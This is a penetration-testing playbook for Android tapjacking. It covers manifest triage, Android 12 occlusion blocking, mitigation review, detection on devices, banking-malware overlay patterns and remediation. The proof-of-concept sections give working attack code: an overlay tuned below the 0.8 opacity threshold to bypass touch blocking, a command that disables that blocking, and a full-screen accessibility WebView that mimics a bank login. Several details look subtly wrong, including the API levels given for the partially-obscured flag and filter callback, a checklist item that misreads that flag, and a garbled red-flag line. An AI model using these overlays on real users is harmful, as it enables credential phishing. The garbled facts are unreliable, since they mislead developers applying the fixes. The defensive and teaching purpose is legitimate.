# Tapjacking — Android Field Playbook

## Scope and Preconditions

| Item | Requirement |
|---|---|
| Platform | Android 8.0+ device/emulator; Android 12+ (API 31) behavior differs materially from ≤ API 30 |
| Device access | `adb` shell access to a test device (lab device, rooted emulator, or corporate test fleet) |
| Test app | A victim APK whose exported activity you will launch under a hostile overlay |
| Overlay app | Your own PoC APK signed by you, installed via `adb install` |
| Attacker UID | Overlay runs as a different UID than the victim; `TYPE_APPLICATION_OVERLAY` requires `SYSTEM_ALERT_WINDOW` granted by the user |
| Permissions | Android 12+ auto-grants `SYSTEM_ALERT_WINDOW` only on install-time; Android 13+ requires explicit grant |
| Legal | Only on assets you are authorized to test; overlays are user-visible on the device |

---

## Assessment Workflow

1. Pull the target APK and decompile.
2. Enumerate exported activities and the SDK floor.
3. Identify sensitive exported screens (settings, permissions, purchase, login).
4. Confirm which protection the app actually implements.
5. Test with a low-alpha overlay under the real device's policy.
6. Confirm exploitability by observing that the victim activity performed the action while the user saw the overlay.

---

## Static Triage of the Target APK

### When to use
Use first, before any device work — it determines whether tapjacking is even worth attempting and which mitigation you must defeat.

### Actions

1. Decode the manifest:

```bash
apktool d -f -o app-decoded target.apk
aapt2 dump xmltree target.apk --file AndroidManifest.xml
```

2. Extract exported components. On API 31+, `android:exported` is mandatory when an `intent-filter` exists; on ≤ API 30 an activity with an intent-filter is exported by default.

| Manifest attribute | Exploitability impact |
|---|---|
| `exported="true"` + `intent-filter` | Directly launchable by any app |
| `exported="false"` | Not reachable by a third-party overlay app |
| `permission="..."` on the activity | Attacker must hold the same permission; requires signature-level or system grant |
| `android:taskAffinity` + `launchMode="singleTask"` | Overlay may need to launch the victim into its own task |
| `android:minSdkVersion` | If `< 30`, legacy default touch handling applies |

3. Read the SDK floor:

```bash
aapt dump badging target.apk | grep -E "sdkVersion|targetSdkVersion"
```

4. Search for existing mitigations in code and resources:

```bash
grep -rn "filterTouchesWhenObscured" app-decoded/
grep -rn "setFilterTouchesWhenObscured" app-decoded/smali/
grep -rn "onFilterTouchEventForSecurity" app-decoded/smali/
grep -rn "FLAG_WINDOW_IS_PARTIALLY_OBSCURED" app-decoded/smali/
grep -rn "accessibilityDataSensitive" app-decoded/res/
grep -rn "FLAG_SECURE" app-decoded/smali/
```

5. Build a triage table (one row per exported activity):

| Activity | Exported | Permission | Sensitive? | Obscured filter? | Partially-obscured check? | Verdict |
|---|---|---|---|---|---|---|

---

## Runtime Detection of Blocked Touches

### When to use
Use to confirm whether Android 12+ is dropping your overlay's touches before you invest in a more complex PoC.

### Actions

1. Start a live log and trigger a tap through the overlay:

```bash
adb logcat -c
adb logcat | grep -i -E "Untrusted touch|occlusion|BLOCK_UNTRUSTED"
```

2. Expected on Android 12+ with a hostile `TYPE_APPLICATION_OVERLAY` (opacity ≥ 0.8):

```
Untrusted touch due to occlusion by <package>
```

3. Absence of the line means either the overlay alpha is below the threshold, the window type is trusted, or the tap did not reach the overlay.

---

## Android 12+ "Block Untrusted Touches" Behavior

### When to use
Use to understand and toggle the platform-level defense while crafting a PoC on a test device.

### Preconditions
Android 12 (API 31) or newer. The compat feature is enabled by default.

### Facts to encode in the report

| Condition | Effect |
|---|---|
| Overlay type `TYPE_APPLICATION_OVERLAY`, alpha ≥ 0.8, different UID | Touch dropped by default |
| Overlay alpha < 0.8 | Block bypassed; taps pass to the overlay |
| Fully transparent overlay | Not classified as opaque → bypass |
| Trusted window types (accessibility, IME, assistant) | Events still delivered |
| Partial occlusion leaving target visible | Not auto-blocked |

### Actions

1. Disable the block for a specific package (PoC crafting only):

```bash
adb shell am compat disable BLOCK_UNTRUSTED_TOUCHES com.example.victim
```

2. Restore default behavior:

```bash
adb shell am compat reset BLOCK_UNTRUSTED_TOUCHES com.example.victim
```

3. List all compat state for a package:

```bash
adb shell am compat list com.example.victim
```

---

## Partial-Occlusion Mitigation (Developer-Side Review)

### When to use
Use during a code review of a target that implements this mitigation, to verify the check is correct and not bypassable.

### Preconditions
Android 12+ (API 31) exposes `FLAG_WINDOW_IS_PARTIALLY_OBSCURED`; the callback exists from API 31.

### Reference implementation

```java
@Override
public boolean onFilterTouchEventForSecurity(MotionEvent event) {
    if ((event.getFlags() & MotionEvent.FLAG_WINDOW_IS_PARTIALLY_OBSCURED) != 0) {
        return false; // drop tap when anything partially obscures us
    }
    return super.onFilterTouchEventForSecurity(event);
}
```

### Review checklist

| Check | Question |
|---|---|
| Coverage | Are all sensitive views protected, or only the top-level container? |
| Scope | Does the override live on the root view that contains the sensitive controls? |
| Window flag | Does the activity also set `FLAG_WINDOW_IS_PARTIALLY_OBSCURED` on its own window? |
| Completeness | Are dialogs, fragments, RecyclerView item views, and WebViews covered? |
| Fallback | Does the app also handle ≤ API 30, where the flag does not exist? |

---

## Legacy `filterTouchesWhenObscured` Mitigation

### When to use
Use when the target declares `android:filterTouchesWhenObscured="true"` or calls `setFilterTouchesWhenObscured(true)` — these only work where the platform blocks obscured touches, so the SDK floor decides exploitability.

### Preconditions
- Layout attribute or view method; effective on versions where the framework drops obscured touches.
- The activity's `android:windowIsTranslucent` / theme affects whether the target window is considered obscured.

### Actions

1. Confirm the attribute is present in the compiled layout:

```bash
aapt2 dump xmltree target.apk --file res/layout/activity_main.xml | grep -i filterTouches
```

2. Confirm the runtime call:

```bash
grep -rn "setFilterTouchesWhenObscured" app-decoded/smali/
```

3. Verify the whole sensitive surface is covered (attribute must be on each sensitive view, not only the root layout).

4. Test with the victim's window fully obscured by your overlay. If the tap is dropped, the mitigation is active for that view.

5. Test with a **partial** overlay that leaves the target control visible. `filterTouchesWhenObscured` does not cover this case — only `onFilterTouchEventForSecurity` with the partially-obscured flag does.

### Reference implementation

```java
findViewById(R.id.sensitive_button).setFilterTouchesWhenObscured(true);
```

```xml
<Button
    android:id="@+id/sensitive_button"
    android:layout_width="wrap_content"
    android:layout_height="wrap_content"
    android:filterTouchesWhenObscured="true" />
```

---

## Building the Overlay PoC

### When to use
Use to construct a minimal hostile overlay for a controlled lab test of a single exported activity.

### Preconditions
- Your PoC APK requests `SYSTEM_ALERT_WINDOW`.
- `adb shell appops set com.example.attacker SYSTEM_ALERT_WINDOW allow` grants the overlay capability without manual user interaction on most builds.

### Minimal overlay window parameters

```java
WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
        WindowManager.LayoutParams.MATCH_PARENT,
        WindowManager.LayoutParams.MATCH_PARENT,
        WindowManager.LayoutParams.TYPE_APPLICATION_OVERLAY,
        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_NOT_TOUCH_MODAL,
        android.graphics.PixelFormat.TRANSLUCENT);
lp.setAlpha(0.7f); // below the 0.8 opacity threshold to bypass Android 12 blocking
```

### Actions

1. Grant overlay permission:

```bash
adb shell appops set com.example.attacker SYSTEM_ALERT_WINDOW allow
adb shell appops get com.example.attacker SYSTEM_ALERT_WINDOW
```

2. Launch the target's exported activity directly:

```bash
adb shell am start -n com.example.victim/.ExportedActivity
```

3. Show the overlay over the target, then tap the region where the target's control sits.

4. Confirm the tap landed on the victim despite the overlay (evidence of exploitability).

### Tuning table

| Goal | Parameter |
|---|---|
| Bypass Android 12 blocking | `lp.setAlpha(0.7f)` (or `< 0.8`) |
| Pass touches through to the victim | `FLAG_NOT_FOCUSABLE | FLAG_NOT_TOUCH_MODAL` + `TYPE_APPLICATION_OVERLAY` |
| Block the victim's own controls | Omit `FLAG_NOT_TOUCH_MODAL` and set `FLAG_NOT_FOCUSABLE` off so the overlay consumes input |
| Full-screen phishing UI | Use `TYPE_ACCESSIBILITY_OVERLAY` instead (requires Accessibility Service) |

---

## Existing Tapjacking PoC Tooling

### When to use
Use when you need a ready-made exported-activity overlay rather than writing your own.

| Tool | Use |
|---|---|
| Tapjacking-ExportedActivity | Launches the most recent installed app, then overlays it. Build from its README; the target package/activity is configurable in-app. |
| FloatingWindowApp | Generic floating-window overlay for clickjacking PoCs; old codebase, expect build issues. |
| Qark | Static analyzer plus `--exploit-apk` PoC generator. Unmaintained; `--exploit-apk --sdk-path /path/to/Android/sdk` produces a test overlay APK. Verify output before use. |

### Actions

1. Clone and build the overlay PoC:

```bash
git clone https://github.com/carlospolop/Tapjacking-ExportedActivity
cd Tapjacking-ExportedActivity && ./gradlew assembleDebug
adb install -r app/build/outputs/apk/debug/app-debug.apk
```

2. Generate a PoC with Qark (unmaintained — treat output as untrusted):

```bash
qark --apk target.apk --exploit-apk --sdk-path "$ANDROID_HOME" --output output/
```

3. In every case, verify the overlay's alpha, window type, and touch flags before trusting a negative result.

---

## Accessibility Overlay Phishing — Authorized Simulation

### When to use
Use to validate whether a target (banking, wallet, crypto app) can detect a full-screen overlay drawn by an Accessibility Service, and whether its own defenses (accessibility-data sensitivity, `FLAG_SECURE`, obscured filtering) hold.

### Preconditions
- Android 8.0+ device with the Accessibility Service enabled by the user (cannot be enabled silently by the app itself).
- The target app installed.
- Explicit written authorization for this simulation.

### How the technique works (for the assessment)

1. The app requests `BIND_ACCESSIBILITY_SERVICE` and presents a fake enabling dialog.
2. Once enabled, it inflates a full-screen `WebView` into the window manager using `TYPE_ACCESSIBILITY_OVERLAY`.
3. Because the window type is trusted, the platform's occlusion blocking does not apply, and touches can be forwarded to the app underneath.
4. It queries installed packages to select a matching overlay template, harvests credentials, and can drive the UI with `performGlobalAction` and `GestureDescription`.

### Overlay construction reference

```java
WebView phishingView = new WebView(getApplicationContext());
phishingView.getSettings().setJavaScriptEnabled(true);
phishingView.loadUrl("file:///android_asset/bank_login.html");

WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
WindowManager.LayoutParams lp = new WindowManager.LayoutParams(
        WindowManager.LayoutParams.MATCH_PARENT,
        WindowManager.LayoutParams.MATCH_PARENT,
        WindowManager.LayoutParams.TYPE_ACCESSIBILITY_OVERLAY,
        WindowManager.LayoutParams.FLAG_NOT_FOCUSABLE
                | WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE,
        android.graphics.PixelFormat.TRANSLUCENT);
wm.addView(phishingView, lp);
```

### Test procedure

| Step | Action | Evidence to capture |
|---|---|---|
| 1 | Install the simulated overlay app on a clean test device | — |
| 2 | `adb shell pm list packages -3 -e BIND_ACCESSIBILITY_SERVICE` before and after enabling | Before/after package list |
| 3 | Enable the service via Settings → Accessibility | Screenshot of enabled state |
| 4 | Launch the target app | Screenshot of target under overlay |
| 5 | Attempt the protected action (grant permission, purchase, login) | Whether the target proceeded |
| 6 | Confirm occlusion defenses | Logcat for dropped touches |

### Target-side defenses to validate

| Defense | Platform | Effect |
|---|---|---|
| `android:accessibilityDataSensitive="accessibilityDataPrivateYes"` | Android 14+ | Blocks non-Play-Store accessibility services from reading sensitive view data |
| `setFilterTouchesWhenObscured(true)` | All | Drops touches when the window is obscured |
| `onFilterTouchEventForSecurity` + partially-obscured flag | Android 12+ | Drops taps under partial occlusion |
| `FLAG_SECURE` | All | Blocks screenshots/screen recording of the window |

---

## Detection and Monitoring on a Device

### When to use
Use to hunt for overlay abuse and accessibility abuse on managed or suspected-compromised devices.

### Actions

1. List enabled accessibility services:

```bash
adb shell pm list packages -3 -e BIND_ACCESSIBILITY_SERVICE
adb shell settings get secure enabled_accessibility_services
adb shell settings get secure accessibility_enabled
```

2. Find apps holding overlay permission:

```bash
adb shell appops get --uid SYSTEM_ALERT_WINDOW 2>/dev/null
adb shell cmd appops get | grep -i -B2 SYSTEM_ALERT_WINDOW
```

3. Enumerate windows owned by suspicious packages while the target is foreground:

```bash
adb shell dumpsys window windows | grep -E "Window\{|mOwnerUid|TYPE_APPLICATION_OVERLAY|TYPE_ACCESSIBILITY_OVERLAY"
```

4. Watch for overlay-related activity:

```bash
adb logcat | grep -i -E "Untrusted touch|occlusion|accessibility|WindowManager"
```

5. Flag for manual review:

| Signal | Meaning |
|---|---|
| Accessibility service enabled from a sideloaded package | Overlay / auto-tap capability |
| `SYSTEM_ALERT_WINDOW` allowed for a package not in the MDM allowlist | Tapjacking enabler |
| `TYPE_ACCESSIBILITY_OVERLAY` window from an unknown UID | Full-screen phishing overlay |
| `Untrusted touch due to occlusion by` | Overlay attempt on a protected target |

---

## Malware Behavioral Patterns (Detection Reference)

### When to use
Use to write detections and to recognize overlay-based techniques in the field.

| Family / class | Overlay behavior | Detection angle |
|---|---|---|
| HOOK / Ermac variants | Near-transparent overlay (fake NFC prompt) capturing gestures and lock-screen PINs while forwarding touches; delivered via Accessibility/ATS module | Accessibility service + transparent overlay co-occurrence |
| Anatsa / TeaBot droppers | Per-app overlays for hundreds of banking and crypto apps; full-screen "maintenance" overlay to stall the victim while the ATS completes transfers | Overlay package list with dozens of target package names |
| Hidden-VNC banking RATs | Short-lived phishing overlay for credential capture, then covert VNC + Accessibility to replay taps with minimal on-device artifacts | VNC/dropbox-like server traffic + Accessibility |
| Accessibility banking trojans (ToxicPanda, BrasDex, Sova class) | Full-screen `WebView` phishing screen imitating the target brand; package list used to pick the template; `performGlobalAction` / `GestureDescription` used to automate transactions | Overlay HTML assets in APK; Accessibility API usage |

### Behavioral red flags

- `TYPE_ACCESSIBILITY_OVERLAY` window with `TYPE_ACCESSIBILITY_OVERLAY` + `FLAG_NOT_FOCUSABLE` while a foreground banking app is displayed.
- Accessibility service requesting `dispatchGesture` / `performGlobalAction` during an active banking session.
- Package list of target apps embedded in the malware assets.
- Overlay drawn and dismissed within a short window (phishing-then-hide pattern).

---

## Findings Template

| Field | Content |
|---|---|
| Target package / version | |
| `minSdkVersion` / `targetSdkVersion` | |
| Exported activity exploited | |
| Obfuscating permission (if any) | |
| Platform behavior observed (Android 12+ blocked? alpha bypass?) | |
| Mitigation present (`filterTouchesWhenObscured` / partially-obscured handler / `accessibilityDataSensitive` / `FLAG_SECURE`) | |
| Action performed by victim under overlay | |
| Evidence (screenshots, logcat, video) | |
| Remediation | Apply `onFilterTouchEventForSecurity` (API 31+) **and** `setFilterTouchesWhenObscured(true)` (legacy), or remove the exported activity / require a permission |

### Remediation priority

1. Remove the exported activity or protect it with a signature-level permission.
2. Apply `onFilterTouchEventForSecurity` with `FLAG_WINDOW_IS_PARTIALLY_OBSCURED` on sensitive views (API 31+).
3. Apply `setFilterTouchesWhenObscured(true)` / `android:filterTouchesWhenObscured="true"` for API ≤ 30 devices.
4. On Android 14+, set `android:accessibilityDataSensitive="accessibilityDataPrivateYes"` on sensitive views.
5. Add `FLAG_SECURE` to credential and transaction screens to limit overlay capture and screen capture.

---

## Command Quick Reference

```bash
# Manifest / SDK triage
apktool d -f -o app-decoded target.apk
aapt2 dump xmltree target.apk --file AndroidManifest.xml
aapt dump badging target.apk | grep -E "sdkVersion|targetSdkVersion"

# Platform occlusion policy
adb shell am compat disable BLOCK_UNTRUSTED_TOUCHES com.example.victim
adb shell am compat reset  BLOCK_UNTRUSTED_TOUCHES com.example.victim
adb shell am compat list com.example.victim

# Overlay permission
adb shell appops set com.example.attacker SYSTEM_ALERT_WINDOW allow

# Launch exported victim activity
adb shell am start -n com.example.victim/.ExportedActivity

# Occlusion logging
adb logcat -c && adb logcat | grep -i -E "Untrusted touch|occlusion"

# Accessibility / overlay auditing
adb shell pm list packages -3 -e BIND_ACCESSIBILITY_SERVICE
adb shell settings get secure enabled_accessibility_services
adb shell dumpsys window windows | grep -E "Window\{|TYPE_APPLICATION_OVERLAY|TYPE_ACCESSIBILITY_OVERLAY"
```
